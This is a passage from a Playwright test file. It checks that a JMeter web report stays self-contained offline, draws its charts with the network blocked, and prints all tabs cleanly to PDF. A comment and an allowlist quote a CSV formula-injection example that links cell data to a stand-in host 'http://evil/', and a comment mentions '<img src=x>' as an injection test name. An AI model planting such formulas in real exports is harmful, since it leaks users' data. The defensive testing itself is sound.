import { test, expect, type Browser, type BrowserContext, type Page } from '@playwright/test';
import * as fs from 'fs';
import * as path from 'path';
import { getReportPath } from './helpers';
import { REQUIRED_FIXTURES } from '../global-setup';

/**
 * Offline and print (M-WIR-DISPLAY-04, check family W22): the report held to its promise of being one file that needs
 * no network, and to what its print stylesheet says it prints.
 *
 *   - no address outside the file (docs/FEATURES.md, line 3: "No server, no CDN, no internet required — just open in
 *     any browser"; CLAUDE.md "one HTML file with no network dependencies — that self-containment is a hard product
 *     promise"): every WIR report under test-results/ is read as text, and nothing in it loads from outside its own
 *     folder;
 *   - every fixture opened with the network blocked (an offline context, every request but the report's own files
 *     refused and logged): it asks for its own file, and its `-data.js` sidecar where it has one (Tutorial 01: "keep it
 *     beside the HTML"), and draws every chart its run has, worked out from its CI/CD JSON and folder, never from the page;
 *   - the printed report (page.pdf(), A4, the Light theme, printed the way a reader prints: open it, print), read by
 *     pdf-reader.js with Node's own zlib: every tab the report offers is in the PDF ("Print every tab, not just the one
 *     that happens to be active", report.css), no control is ("Controls that do nothing on paper"), and every chart is
 *     drawn across its box, wholly on one page, whatever tab is on screen ("blank boxes on paper ... cannot be told from
 *     no data", report.js initAllPendingCharts; F-251: a chart of another tab was a strip 100 px wide).
 *
 * Where today's page does not keep a promise, the test pins what it does and names the candidate that reports it
 * (C-0259, C-0260, C-0263), so the gate stays green and a change shows. Each check returns its problems; a planted
 * fault, a copy of a report with one thing changed, must make its check find at least one.
 *
 * made with love for performance testing
 */

// eslint-disable-next-line @typescript-eslint/no-var-requires
const { readPdf } = require('../pdf-reader');

test.describe.configure({ timeout: 180000 });

const CANDIDATE_CONTROLS = 'C-0259';
const CANDIDATE_HIDDEN_TAB = 'C-0260';
const CANDIDATE_CUT = 'C-0263';

/** Only Chromium writes a PDF from a script; on Firefox and WebKit (WIR_BROWSER) the offline half of this file runs. */
const NO_PDF = 'page.pdf() is Chromium\'s: nothing is printed in this browser';

/** The charts a page break surely cuts in two today (C-0263): none on A4. Until 2026-12-26 E26 was here: the Asserts and
 *  Server cards above its Summary chart pushed the chart across a page's end. The Apdex card is a line taller since it
 *  names its two limits, and E26's chart now falls beside that end. The print stylesheet is as it was: the chart's
 *  section is still not one it keeps whole, so another paper or a longer card can cut it. */
const CUT_TODAY: Record<string, string[]> = {};
/** On E26 and E37 the same two cards bring the chart so near a page's end that the system's font decides (E37's passed it
 *  by 10 of its 200 points on macOS, 2026-12-23): cut or whole, that one chart. A cut chart on any other report is new. */
const CUT_BY_THE_FONT: Record<string, string[]> = { E26: ['summary-response-time-chart'], E37: ['summary-response-time-chart'] };

const ROOT = path.resolve(__dirname, '..', '..', '..');
const RESULTS = path.join(ROOT, 'test-results');
const VIEWPORT = { width: 1280, height: 900 };
const PRINT = { format: 'A4' as const, margin: { top: '10mm', bottom: '10mm', left: '10mm', right: '10mm' } };

/** How much of its box's width a chart's ink covers at least. The donut of the error types is 210 px wide in a box of
 *  about 490 px, so it covers 43 % with one type; the strip of F-251 covered 23 % there at most. */
const COVERS = (chart: string) => (chart === 'error-by-type-chart' ? 0.35 : 0.6);

const show = (d: string[]) => d.slice(0, 15).join('\n') + (d.length > 15 ? `\n... and ${d.length - 15} more` : '');
/** Letters and digits only, lower case: a PDF writes text in runs, cased by CSS, with its own spaces. */
const norm = (s: string) => (s || '').toLowerCase().replace(/[^\p{L}\p{N}]+/gu, '');
/**
 * The text run that starts the report's title on a page: the first run that begins the title with at least 3 of its
 * letters, or that, joined with the runs of its size after it, spells the whole title. Chromium splits a line into runs
 * at a kerning pair, so "Real HTTP samples" prints as "R", "eal HT", "TP samples" (E36, M-WIR-CALCULATIONS-01), and
 * one run alone read that title as missing. A prefix of joined runs is not enough: a label printed letter by letter
 * ("R", "E", "A", "D") would begin "Real".
 */
function titleRun(texts: any[], title: string): any {
  const want = norm(title), need = Math.min(3, want.length);
  for (let i = 0; i < texts.length; i++) {
    let got = norm(texts[i].s);
    if (!got || !want.startsWith(got)) continue;
    if (got.length >= need) return texts[i];
    for (let j = i + 1; j < texts.length && got.length < want.length; j++) {
      const n = norm(texts[j].s);
      if (!n) continue;
      if (texts[j].size !== texts[i].size || !want.startsWith(got + n)) break;
      got += n;
    }
    if (got === want) return texts[i];
  }
  return undefined;
}

/* ---------------------------------------------------------------- the reports */

/** A WIR report: the page with WIR's tab bar and Summary panel. JMeter's own dashboard (index.html, content/) is not. */
const isWirReport = (html: string) => html.includes('class="tab-nav"') && html.includes('id="tab-summary"');

function wirReports(dir: string, out: string[] = []): string[] {
  for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
    const p = path.join(dir, e.name);
    if (e.isDirectory()) {
      if (['content', 'playwright-report', 'node_modules', 'planted'].includes(e.name)) continue;
      wirReports(p, out);
    } else if (e.name.endsWith('.html') && e.name !== 'index.html') {
      const head = fs.readFileSync(p, 'utf8');
      if (isWirReport(head)) out.push(p);
    }
  }
  return out;
}

/** The CI/CD JSON written beside a report: `<name>.json`, `baseline.json` beside `baseline.html`. */
function jsonBeside(file: string): any | null {
  const j = file.replace(/\.html$/, '.json');
  // C27, B11 and B15 put a folder where their report's .json must go: such a report has none
  return fs.existsSync(j) && fs.statSync(j).isFile() ? JSON.parse(fs.readFileSync(j, 'utf8')) : null;
}

/* ---------------------------------------------------------------- no address outside the file */

/** Address texts the product writes that load nothing: the inlined ECharts' XML namespaces and licence comments, the
 *  annotations schema's $id, which the page writes as text into the files it downloads, and the example in a report.js
 *  comment about CSV formula injection (`=HYPERLINK("http://evil/"&A1,"x")`). */
const PRODUCT_ADDRESSES = new Set([
  'http://www.w3.org/2000/svg', 'http://www.w3.org/1999/xlink', 'http://www.w3.org/2000/xmlns/',
  'http://www.w3.org/XML/1998/namespace', 'http://www.apache.org/licenses/LICENSE-2.0',
  'https://github.com/ecomfe/zrender/blob/master/LICENSE.txt',
  'https://aharon890.github.io/JmeterWebInsightReport/schema/report-annotations.schema.json', 'http://evil/',
]);

/**
 * The page's markup as a browser tokenises it: comments dropped, the raw text of each script and style cut out (an
 * HTML comment or a script may hold the words `<script src>`), every tag kept. Also each style's text.
 */
function markupOf(html: string): { markup: string; styles: string[] } {
  let out = '';
  const styles: string[] = [];
  let i = 0;
  while (i < html.length) {
    const lt = html.indexOf('<', i);
    if (lt < 0) { out += html.slice(i); break; }
    out += html.slice(i, lt);
    if (html.startsWith('<!--', lt)) { const e = html.indexOf('-->', lt + 4); i = e < 0 ? html.length : e + 3; continue; }
    const m = /^<(script|style)\b[^>]*>/i.exec(html.slice(lt, lt + 400));
    if (m) {
      // found in the text itself, never in a lowercased copy: lowercasing is not one unit for one (İ becomes i and a
      // combining dot), so a copy's index past a sampler named "İ" lands later in the page (WIR-W22-109)
      const closing = new RegExp('</' + m[1], 'ig');
      closing.lastIndex = lt + m[0].length;
      const found = closing.exec(html);
      const close = found ? found.index : -1;
      const end = close < 0 ? html.length : close;
      if (m[1].toLowerCase() === 'style') styles.push(html.slice(lt + m[0].length, end));
      out += m[0] + '</' + m[1] + '>';
      const gt = html.indexOf('>', end);
      i = gt < 0 ? html.length : gt + 1;
      continue;
    }
    out += '<';
    i = lt + 1;
  }
  return { markup: out, styles };
}

const LOADING_ATTRIBUTES = new Set(['src', 'href', 'srcset', 'poster', 'data', 'background', 'action', 'formaction',
  'xlink:href', 'ping', 'manifest', 'cite', 'codebase', 'longdesc']);

/**
 * Each attribute of each tag in the markup, as a browser reads them: a tag runs from `<` and a letter to its `>` outside
 * quotes, and its attributes are read one after another, so neither the text between tags nor the text inside a quoted
 * value is read as an attribute. A sampler named `<img src=x>` is written `&lt;img src=x&gt;`, as text and in a title,
 * and loads nothing (WIR-W22-109; the error tier's N21-N25 run holds 120 such names, M-WIR-ROBUSTNESS-02).
 */
function attributesOf(markup: string): { name: string; value: string }[] {
  const out: { name: string; value: string }[] = [];
  for (const tag of markup.matchAll(/<[a-zA-Z][^\s/>]*((?:"[^"]*"|'[^']*'|[^"'>])*)>/g)) {
    for (const a of tag[1].matchAll(/([^\s"'>/=]+)(?:\s*=\s*("[^"]*"|'[^']*'|[^\s"'=<>`]+))?/g)) {
      out.push({ name: a[1].toLowerCase(), value: a[2] || '' });
    }
  }
  return out;
}

/** What in one built report could make it reach outside its own folder. */
function staticProblems(file: string): string[] {
  const html = fs.readFileSync(file, 'utf8');
  const name = path.relative(RESULTS, file).replace(/\\/g, '/');
  const problems: string[] = [];
  const { markup, styles: styleBodies } = markupOf(html);
  const attributes = attributesOf(markup);
  for (const { name: attr, value } of attributes) {
    if (!LOADING_ATTRIBUTES.has(attr)) continue;
    const raw = value.replace(/^["']|["']$/g, '').trim();
    for (const v of attr === 'srcset' ? raw.split(',').map((x) => x.trim().split(/\s+/)[0]) : [raw]) {
      if (!v || v.startsWith('#') || /^(data|blob|javascript|about):/i.test(v)) continue;
      if (/^[a-z][a-z0-9+.-]*:|^\/\//i.test(v)) { problems.push(`${name}: ${attr}="${v}" names an address outside the file`); continue; }
      const target = path.resolve(path.dirname(file), v.split(/[?#]/)[0]);
      if (path.dirname(target) !== path.dirname(file)) problems.push(`${name}: ${attr}="${v}" names a file outside the report's folder`);
      else if (!fs.existsSync(target)) problems.push(`${name}: ${attr}="${v}" names a file that is not beside the report`);
    }
  }
  if (/<meta[^>]+http-equiv\s*=\s*["']?refresh/i.test(markup)) problems.push(`${name}: a <meta http-equiv=refresh>`);
  if (/<base\b/i.test(markup)) problems.push(`${name}: a <base> element`);
  // styles: the <style> bodies and style attributes
  const styles = styleBodies.join('\n') +
    attributes.filter((a) => a.name === 'style').map((a) => a.value).join('\n');
  for (const m of styles.matchAll(/url\(\s*(['"]?)([^'")]*)\1\s*\)/gi)) {
    if (!/^data:/i.test(m[2].trim()) && !m[2].trim().startsWith('#')) problems.push(`${name}: CSS url(${m[2]})`);
  }
  for (const m of styles.matchAll(/@import\s+[^;]+/gi)) problems.push(`${name}: CSS ${m[0].trim()}`);
  // every address text in the file: one the product writes, or one the run's own data holds
  const runText = (() => { const j = jsonBeside(file); return j ? JSON.stringify(j) : ''; })();
  const seen = new Set<string>();
  for (const m of html.matchAll(/(?:https?|ftp|wss?|file):\/\/[^\s"'<>()\\`]+/gi)) {
    const a = m[0].replace(/[.,;:]+$/, '');
    if (seen.has(a)) continue;
    seen.add(a);
    if (PRODUCT_ADDRESSES.has(a)) continue;
    // the page writes a name's & as &amp;, the JSON as it is
    if (runText && (runText.includes(a) || runText.includes(a.replace(/&amp;/g, '&')))) continue;
    problems.push(`${name}: the address text ${a} is neither one the product writes nor in the run's own data`);
  }
  return problems;
}

/* ---------------------------------------------------------------- the network blocked */

interface Offline { context: BrowserContext; page: Page; requests: string[]; refused: string[]; failed: string[]; errors: string[] }

/** A fresh context with no network: offline, and every request that is not a file beside the report refused and logged. */
async function openOffline(browser: Browser, file: string): Promise<Offline> {
  // Playwright's WebKit refuses files too when it is offline ("WebKit encountered an internal error"); there the route
  // below alone refuses, and logs, every address outside the report's folder
  const offline = browser.browserType().name() !== 'webkit';
  const context = await browser.newContext({ offline, viewport: VIEWPORT });
  await context.addInitScript(() => { try { localStorage.setItem('wir_darkMode', 'false'); } catch (e) { /* ignore */ } });
  const dir = path.resolve(path.dirname(file));
  const own = (url: string) => { const f = fileOfUrl(url); return !!f && path.dirname(f) === dir; };
  const o: Offline = { context, page: null as any, requests: [], refused: [], failed: [], errors: [] };
  await context.route('**/*', (route) => {
    const url = route.request().url();
    if (own(url) || url.startsWith('data:') || url.startsWith('blob:')) return route.continue();
    o.refused.push(url);
    return route.abort('internetdisconnected');
  });
  const page = await context.newPage();
  page.on('request', (r) => { if (!r.url().startsWith('data:') && !r.url().startsWith('blob:')) o.requests.push(r.url()); });
  page.on('requestfailed', (r) => { if (!r.url().startsWith('data:')) o.failed.push(`${r.url()} (${r.failure() && r.failure()!.errorText})`); });
  page.on('pageerror', (e) => o.errors.push(e.message));
  o.page = page;
  await page.goto('file:///' + file.replace(/\\/g, '/'));
  await page.waitForTimeout(600);
  return o;
}

/** The file a file: address names, or null. */
function fileOfUrl(url: string): string | null {
  if (!url.startsWith('file:')) return null;
  try { return path.resolve(decodeURIComponent(new URL(url).pathname).replace(/^\/([A-Za-z]:)/, '$1')); } catch (e) { return null; }
}

const urlFile = (url: string) => { try { return path.basename(decodeURIComponent(new URL(url).pathname)); } catch (e) { return url; } };

function requestProblems(o: Offline, file: string): string[] {
  const p: string[] = [];
  const asked = Array.from(new Set(o.requests.map(urlFile))).sort();
  const sidecar = (() => {
    const m = /<script\b[^>]*\ssrc="([^"]+)"[^>]*>/i.exec(markupOf(fs.readFileSync(file, 'utf8')).markup);
    return m ? m[1] : null;
  })();
  // Playwright's Firefox reports no request for a file, the page's own included, and every request to another address
  // (2026-12-24): there the list must be empty, and a data file that did not load shows as charts that did not draw
  const filesReported = o.context.browser()!.browserType().name() !== 'firefox';
  const expected = filesReported ? [path.basename(file)].concat(sidecar ? [sidecar] : []).sort() : [];
  if (JSON.stringify(asked) !== JSON.stringify(expected)) p.push(`asked for ${JSON.stringify(asked)}, where its own files are ${JSON.stringify(expected)}`);
  for (const r of o.refused) p.push(`tried to reach ${r} with the network blocked`);
  for (const f of o.failed) p.push(`a request failed: ${f}`);
  for (const e of o.errors) p.push(`page error: ${e}`);
  return p;
}

/** The charts a fixture's run has, from its CI/CD JSON and folder (the rules of docs/FEATURES.md "Charts"). */
function chartSet(file: string): string[] {
  const j = jsonBeside(file);
  if (!j) throw new Error(`no CI/CD JSON beside ${file}`);
  const ids = ['summary-response-time-chart', 'response-time-chart', 'throughput-chart', 'response-codes-chart',
    'percentile-bar-chart', 'scatter-chart', 'heatmap-chart'];
  if (j.totalErrors > 0) ids.push('error-rate-chart', 'error-by-type-chart', 'error-by-sampler-chart', 'error-timeline-chart');
  if (!(j.tool && j.tool.name && j.tool.name !== 'JMeter')) ids.push('bytes-throughput-chart', 'connect-latency-chart');
  if (fs.existsSync(path.join(path.dirname(file), 'baseline.json'))) ids.push('compare-rt-chart', 'compare-tp-chart');
  return ids.sort();
}

/** Ink on a chart's canvases: how many pixels are not transparent. */
const inkOf = (page: Page, selector: string) => page.evaluate((sel) => Array.from(document.querySelectorAll(sel)).map((el) => {
  let ink = 0;
  for (const c of Array.from(el.querySelectorAll('canvas')) as HTMLCanvasElement[]) {
    try { const d = c.getContext('2d')!.getImageData(0, 0, c.width, c.height).data; for (let i = 3; i < d.length; i += 4) if (d[i]) ink++; } catch (e) { /* ignore */ }
  }
  return { id: el.id, ink, w: (el.querySelector('canvas') as HTMLCanvasElement | null)?.width || 0 };
}), selector);

/** Open every tab the report offers, as a reader does, and say which chart drew nothing, and which drew where none was expected. */
async function chartsDrawnProblems(page: Page, expected: string[]): Promise<string[]> {
  const tabs: string[] = await page.$$eval('.tab-btn', (bs) => bs.filter((b) => (b as HTMLElement).offsetParent).map((b) => (b as HTMLElement).dataset.tab!));
  const drawn = new Map<string, number>();
  for (const t of tabs) {
    await page.click(`.tab-btn[data-tab="${t}"]`);
    await page.waitForTimeout(450);
    for (const c of await inkOf(page, `#tab-${t} [_echarts_instance_][id$="-chart"]`)) drawn.set(c.id, Math.max(drawn.get(c.id) || 0, c.ink));
  }
  await page.click('.tab-btn[data-tab="summary"]');
  await page.waitForTimeout(450);
  const p: string[] = [];
  for (const id of expected) {
    if (!drawn.has(id)) p.push(`${id}: no chart was made`);
    else if (!drawn.get(id)) p.push(`${id}: the chart is blank`);
  }
  for (const id of drawn.keys()) if (!expected.includes(id)) p.push(`${id}: a chart the run's data does not call for`);
  return p;
}

/** A Samplers row's detail charts and, on a run with server data, the Server tab's charts. */
async function detailAndServerProblems(page: Page, hasServerSeries: boolean): Promise<string[]> {
  const p: string[] = [];
  await page.click('.tab-btn[data-tab="samplers"]');
  await page.waitForTimeout(400);
  await page.locator('#samplerTable tbody tr[data-sampler] td:nth-child(2)').first().click();
  await page.waitForTimeout(900);
  const detail = await inkOf(page, 'tr.sampler-detail-row [_echarts_instance_]');
  if (!detail.length) p.push('the first Samplers row opened no detail chart');
  for (const d of detail) if (!d.ink) p.push(`detail chart ${d.id}: blank`);
  if (hasServerSeries) {
    await page.click('.tab-btn[data-tab="server"]');
    await page.waitForTimeout(400);
    await page.evaluate(() => (window as any).WIR.serverKpis.expandAll());
    await page.waitForTimeout(1200);
    const server = await inkOf(page, '#tab-server [_echarts_instance_]');
    if (!server.length) p.push('the Server tab drew no chart with every row open');
    for (const d of server) if (!d.ink) p.push(`server chart ${d.id}: blank`);
  }
  return p;
}

/* ---------------------------------------------------------------- the printed report */

/** Buttons whose text is the page's information, not an action: a column's name (a sort header), a verdict badge, an
 *  assert's name, a cell's verdict mark, a count of matches. They belong on paper. */
const CONTENT_BUTTONS = ['button.status-badge', 'button.wir-gate-badge', 'button.wir-kpi-name', 'button.wir-cell-verdict', 'button.wir-link',
  // since F-262: a request's name, which opens its row, its PASS or FAIL, and the i whose words are its title
  'button.wir-row-open', 'button.assert-badge-mini', 'button.sampler-note-icon', 'button.info-icon'];

/** The controls the printed page shows today, the kinds C-0259 lists: measured 2026-12-22 over the 26 fixtures. */
const PRINTED_CONTROLS_TODAY = [
  'button#addAssertBtn', 'button#cbModeToggle', 'button#copyAssertsFileBtn', 'button#copyAssertsOnlyBtn', 'button#copyVerdictBtn',
  'button#darkModeToggle', 'button#editDocumentBtn', 'button#emptyAddAssertBtn', 'button#emptyGenerateBtn', 'button#generateAssertsBtn',
  'button#openAssertsBtn', 'button#openFileBtn', 'button#openServerBtn', 'button#saveAssertsBtn', 'button#serverAddComponent',
  'button#serverEditDocumentBtn', 'button#serverExpandAll', 'button#serverLineColorDot', 'button#serverSaveBtn',
  'button.column-toggle-btn', 'button.filter-toggle-btn', 'button.wir-btn', 'button.wir-group-toggle',
  'button.wir-row-toggle', 'button.wir-tree-toggle', 'button.wir-type-card',
  'input#thErrorRate', 'input#thMean', 'input#thP95', 'input#thP99', 'input#thThroughput', 'textarea#notesTextarea',
];

interface PrintFacts {
  titlePx: number; title: string;
  tabs: { name: string; offered: boolean; printed: boolean; headings: string[] }[];
  charts: { id: string; panel: string; heightPx: number; widthShare: number }[];
  controls: { kind: string; label: string; panel: string }[];
  controlLabels: string[];
}

/** What the page says it prints: its tabs, their headings, the charts and the controls shown under print media. */
async function printFacts(page: Page, offered: string[]): Promise<PrintFacts> {
  await page.emulateMedia({ media: 'print' });
  const facts = await page.evaluate(({ offered, content }) => {
    const shown = (el: Element) => el.getClientRects().length > 0 && getComputedStyle(el).visibility !== 'hidden';
    const label = (el: Element) => ((el as HTMLElement).innerText || (el as HTMLInputElement).value || el.getAttribute('aria-label') || el.getAttribute('title') || '').replace(/\s+/g, ' ').trim();
    const kindOf = (el: Element) => el.tagName.toLowerCase() + (el.id ? '#' + el.id : el.classList.length ? '.' + el.classList[0] : '');
    const h1 = document.querySelector('h1') as HTMLElement;
    const tabs = Array.from(document.querySelectorAll('.tab-btn')).map((b) => {
      const name = (b as HTMLElement).dataset.tab!;
      const panel = document.getElementById('tab-' + name);
      // a heading's own words: a button inside it (+ Assert from chart) is a control, judged with the controls
      const words = (h: Element) => {
        const w = document.createTreeWalker(h, NodeFilter.SHOW_TEXT);
        let t = ''; let n: Node | null;
        while ((n = w.nextNode())) {
          const el = n.parentElement!;
          // a control, or the round "i" whose words live in its tooltip
          if (el.closest('button, select, input, textarea, [role=button], .info-icon') || !shown(el)) continue;
          t += n.nodeValue;
        }
        return t.replace(/\s+/g, ' ').trim();
      };
      const headings = panel ? Array.from(panel.querySelectorAll('h1, h2, h3, h4')).filter(shown).map(words).filter((t) => t.length >= 3) : [];
      return { name, offered: offered.includes(name), printed: !!panel && shown(panel), headings };
    });
    const charts = Array.from(document.querySelectorAll('[_echarts_instance_]')).filter(shown).map((el) => ({
      id: el.id || el.className, panel: (el.closest('.tab-panel') || { id: '' }).id, heightPx: el.getBoundingClientRect().height,
      // its width as a share of the page's: a half-width chart beside another is told from a full-width box of its height
      widthShare: el.getBoundingClientRect().width / document.documentElement.clientWidth,
    }));
    const controls = Array.from(document.querySelectorAll('button, input:not([type=hidden]), select, textarea, [role=button]'))
      .filter((el) => shown(el) && !el.closest('th') && !content.includes(kindOf(el)))
      .map((el) => ({ kind: kindOf(el), label: label(el).slice(0, 40), panel: (el.closest('.tab-panel') || { id: 'header' }).id }));
    // the labels of every action control in the document, whether or not it shows: the PDF's text must hold none of them
    const nonControlText = (() => {
      const w = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
      let t = ''; let n: Node | null;
      while ((n = w.nextNode())) if (!(n.parentElement && n.parentElement.closest('button, select, textarea, script, style, [role=button]'))) t += n.nodeValue;
      return t;
    })();
    const controlLabels = Array.from(new Set(Array.from(document.querySelectorAll('button, [role=button]'))
      .filter((el) => !el.closest('th') && !content.includes(kindOf(el)))
      .map((el) => (el.textContent || '').replace(/\s+/g, ' ').trim()).filter((t) => t.length <= 40 && /\p{L}.*\p{L}.*\p{L}.*\p{L}/u.test(t))));
    return { titlePx: parseFloat(getComputedStyle(h1).fontSize), title: h1.innerText.trim(), tabs, charts, controls, controlLabels, nonControlText };
  }, { offered, content: CONTENT_BUTTONS });
  await page.emulateMedia({ media: null });
  const others = norm(facts.nonControlText);
  return { ...facts, controlLabels: facts.controlLabels.filter((l: string) => !others.includes(norm(l))) } as PrintFacts;
}

interface Region { page: number; box: number[]; ink: number; inkBox: number[] | null; covered: number; kind: 'vector' | 'image' }

/** How much of [x0, x1] the intervals cover, once each. */
function coveredLength(spans: number[][], x0: number, x1: number): number {
  const s = spans.map(([a, b]) => [Math.max(a, x0), Math.min(b, x1)]).filter(([a, b]) => b > a).sort((p, q) => p[0] - q[0]);
  let total = 0; let end = -Infinity;
  for (const [a, b] of s) { if (a > end) { total += b - a; end = b; } else if (b > end) { total += b - end; end = b; } }
  return total;
}

/** The drawings in a PDF that can be a chart: a clip that holds inked paths (a canvas printed as vectors) or an image
 *  with an alpha mask (a canvas printed as a picture), in reading order. */
function chartRegions(pages: any[]): { regions: Region[]; pageClip: Map<number, number[]> } {
  const regions: Region[] = [];
  const pageClip = new Map<number, number[]>();
  for (const p of pages) {
    const clips = new Map<string, number[]>();
    for (const q of p.paints) if (q.clip && q.kind === 'path' && q.ink) clips.set(q.clip.map((v: number) => v.toFixed(2)).join(','), q.clip);
    const all = [...clips.values()];
    // the page's own clip, the printable area inside the margins: the widest clip holding paint, when it spans the page
    const root = all.filter((c) => c[2] - c[0] > p.width * 0.85 && c[3] - c[1] > p.height * 0.85).sort((a, b) => (b[2] - b[0]) * (b[3] - b[1]) - (a[2] - a[0]) * (a[3] - a[1]))[0]
      || [0, 0, p.width, p.height];
    pageClip.set(p.number, root);
    for (const c of all) {
      // a clip under 5 pt is a line, not a drawing; the piece of a chart a page break left can be short
      if (c === root || c[3] - c[1] < 5) continue;
      let n = 0; let box: number[] | null = null; const spans: number[][] = [];
      for (const q of p.paints) {
        if (!q.ink || q.box[0] < c[0] - 0.5 || q.box[2] > c[2] + 0.5 || q.box[1] < c[1] - 0.5 || q.box[3] > c[3] + 0.5) continue;
        n++;
        spans.push([q.box[0], q.box[2]]);
        box = box ? [Math.min(box[0], q.box[0]), Math.min(box[1], q.box[1]), Math.max(box[2], q.box[2]), Math.max(box[3], q.box[3])] : q.box.slice();
      }
      regions.push({ page: p.number, box: c, ink: n, inkBox: box, covered: coveredLength(spans, c[0], c[2]) / (c[2] - c[0]), kind: 'vector' });
    }
    for (const q of p.paints) {
      if (q.kind !== 'image' || !q.smask || q.width < 60 || q.height < 60) continue;
      const ib = q.inkBox && q.inkBox.box;
      regions.push({ page: p.number, box: q.full, ink: q.inkBox ? q.inkBox.pixels : 0, inkBox: ib, covered: ib ? (ib[2] - ib[0]) / (q.full[2] - q.full[0]) : 0, kind: 'image' });
    }
  }
  regions.sort((a, b) => a.page - b.page || b.box[3] - a.box[3] || a.box[0] - b.box[0]);
  return { regions, pageClip };
}

interface PrintResult {
  problems: string[];
  onOtherTabs: string[];    // the charts of the tabs not on screen, printed whole (F-251)
  controls: string[];       // C-0259, the kinds
  controlLabels: string[];  // C-0259, as the PDF's text shows them
  hiddenTabsPrinted: string[]; // C-0260
  cut: string[];            // charts a page break cut in two
  cutText: string[];
  pages: number;
  activeCharts: number;
}

/** Print the page as it stands and read the PDF. */
async function printProblems(page: Page, offered: string[], active = 'summary'): Promise<PrintResult> {
  const pdf = await page.pdf(PRINT);
  const pages = readPdf(pdf);
  const facts = await printFacts(page, offered);
  const r: PrintResult = { problems: [], onOtherTabs: [], controls: [], controlLabels: [], hiddenTabsPrinted: [], cut: [], cutText: [], pages: pages.length, activeCharts: 0 };
  const text = norm(pages.map((p: any) => p.text).join(''));
  // the tabs
  for (const t of facts.tabs) {
    if (t.offered) {
      if (!t.printed) r.problems.push(`tab ${t.name}: offered on screen, not printed`);
      for (const h of t.headings) if (!text.includes(norm(h))) r.problems.push(`tab ${t.name}: its heading "${h}" is not in the PDF`);
    } else if (t.printed && t.headings.some((h) => text.includes(norm(h)))) r.hiddenTabsPrinted.push(t.name);
  }
  if (pages.length < facts.tabs.filter((t) => t.offered).length) r.problems.push(`${pages.length} pages for ${facts.tabs.filter((t) => t.offered).length} tabs`);
  for (const p of pages) if (!p.paints.some((q: any) => q.ink)) r.problems.push(`page ${p.number} is empty`);
  // the controls
  r.controls = Array.from(new Set(facts.controls.map((c) => c.kind))).sort();
  r.controlLabels = facts.controlLabels.filter((l) => text.includes(norm(l))).sort();
  // the charts
  const { regions, pageClip } = chartRegions(pages);
  const title = pages[0] && titleRun(pages[0].texts, facts.title);
  if (!title) { r.problems.push(`the report's title "${facts.title}" is not on page 1`); return r; }
  const s = title.size / facts.titlePx; // points per CSS pixel on paper
  if (process.env.W22_DEBUG) {
    console.log('scale', s);
    for (const c of facts.charts) console.log('chart', c.id, c.panel, c.heightPx, c.widthShare.toFixed(3));
    for (const g of regions) console.log('region p' + g.page, g.kind, g.box.map((v) => v.toFixed(1)).join(','), 'h', (g.box[3] - g.box[1]).toFixed(1), 'w', ((g.box[2] - g.box[0]) / (pageClip.get(g.page)![2] - pageClip.get(g.page)![0])).toFixed(3), 'ink', g.ink, 'covered', g.covered.toFixed(2));
  }
  const used = new Set<Region>();
  const inUsed = (g: Region) => [...used].some((u) => u.page === g.page && g.box[0] >= u.box[0] - 0.5 && g.box[2] <= u.box[2] + 0.5 && g.box[1] >= u.box[1] - 0.5 && g.box[3] <= u.box[3] + 0.5);
  const heightOf = (g: Region) => g.box[3] - g.box[1];
  const widthShare = (g: Region) => (g.box[2] - g.box[0]) / (pageClip.get(g.page)![2] - pageClip.get(g.page)![0]);
  // PDF space runs upwards: a box's [1] is its bottom edge, [3] its top
  const atPageBottom = (g: Region) => g.box[1] <= pageClip.get(g.page)![1] + 1;
  const atPageTop = (g: Region) => g.box[3] >= pageClip.get(g.page)![3] - 1;
  // the pages each printed tab takes: the print stylesheet starts every tab but the first on a new page, so a tab begins
  // on the first page after the previous tab's start that holds its first heading
  const startOf = new Map<string, number>();
  let last = 0;
  for (const t of facts.tabs) {
    if (!t.printed || !t.headings.length) continue;
    const at = pages.find((p: any) => p.number > last && norm(p.text).includes(norm(t.headings[0])));
    if (at) { startOf.set('tab-' + t.name, at.number); last = at.number; }
  }
  const starts = [...startOf.values()].sort((a, b) => a - b);
  const pagesOf = (panel: string): [number, number] => {
    const a = startOf.get(panel);
    if (a === undefined) return [1, pages.length];
    const next = starts.find((n) => n > a);
    return [a, next === undefined ? pages.length : next - 1];
  };
  let from = 0;
  for (const c of facts.charts) {
    const want = c.heightPx * s;
    const tol = Math.max(1.5, want * 0.02);
    const [first, lastPage] = pagesOf(c.panel);
    const fits = (g: Region) => g.page >= first && g.page <= lastPage && !used.has(g) && !inUsed(g) && Math.abs(widthShare(g) - c.widthShare) <= 0.12;
    // in reading order, the first drawing of its height and width, or the first piece of it a page break cut off
    let k = from; let rest: Region | null = null;
    for (; k < regions.length; k++) {
      const g = regions[k];
      if (!fits(g)) continue;
      if (Math.abs(heightOf(g) - want) <= tol) break;
      if (atPageBottom(g) && heightOf(g) < want) {
        rest = regions.find((h) => h.page === g.page + 1 && atPageTop(h) && !used.has(h) && Math.abs(h.box[0] - g.box[0]) < 2 && Math.abs(h.box[2] - g.box[2]) < 2 &&
          Math.abs(heightOf(g) + heightOf(h) - want) <= tol + 2) || null;
        if (rest) break;
      }
    }
    if (k >= regions.length) {
      r.problems.push(`chart ${c.id}: no drawing ${want.toFixed(0)} pt tall on ${first === lastPage ? `page ${first}` : `pages ${first}-${lastPage}`}, where its tab prints (blank, or missing)`);
      continue;
    }
    const g = regions[k];
    used.add(g);
    from = k + 1;
    if (rest) {
      used.add(rest);
      from = Math.max(from, regions.indexOf(rest) + 1);
      r.cut.push(c.id);
      r.cutText.push(`chart ${c.id}: cut by the page break between pages ${g.page} and ${rest.page}, ${heightOf(g).toFixed(0)} pt on one and ${heightOf(rest).toFixed(0)} pt on the next`);
      continue;
    }
    const clip = pageClip.get(g.page)!;
    const where = `chart ${c.id} (page ${g.page})`;
    if (!g.ink || !g.inkBox) { r.problems.push(`${where}: blank`); continue; }
    const out = Math.max(clip[0] - g.box[0], g.box[2] - clip[2], clip[1] - g.box[1], g.box[3] - clip[3], clip[0] - g.inkBox[0], g.inkBox[2] - clip[2]);
    if (out > 1) r.problems.push(`${where}: cut, ${out.toFixed(0)} pt of it outside the page's printable area`);
    // the share of its box's width that ink covers: a chart drawn into a corner covers its corner, whatever stray label
    // or handle sits elsewhere in the box
    const share = g.covered;
    const onScreen = c.panel === `tab-${active}`;
    if (onScreen) r.activeCharts++;
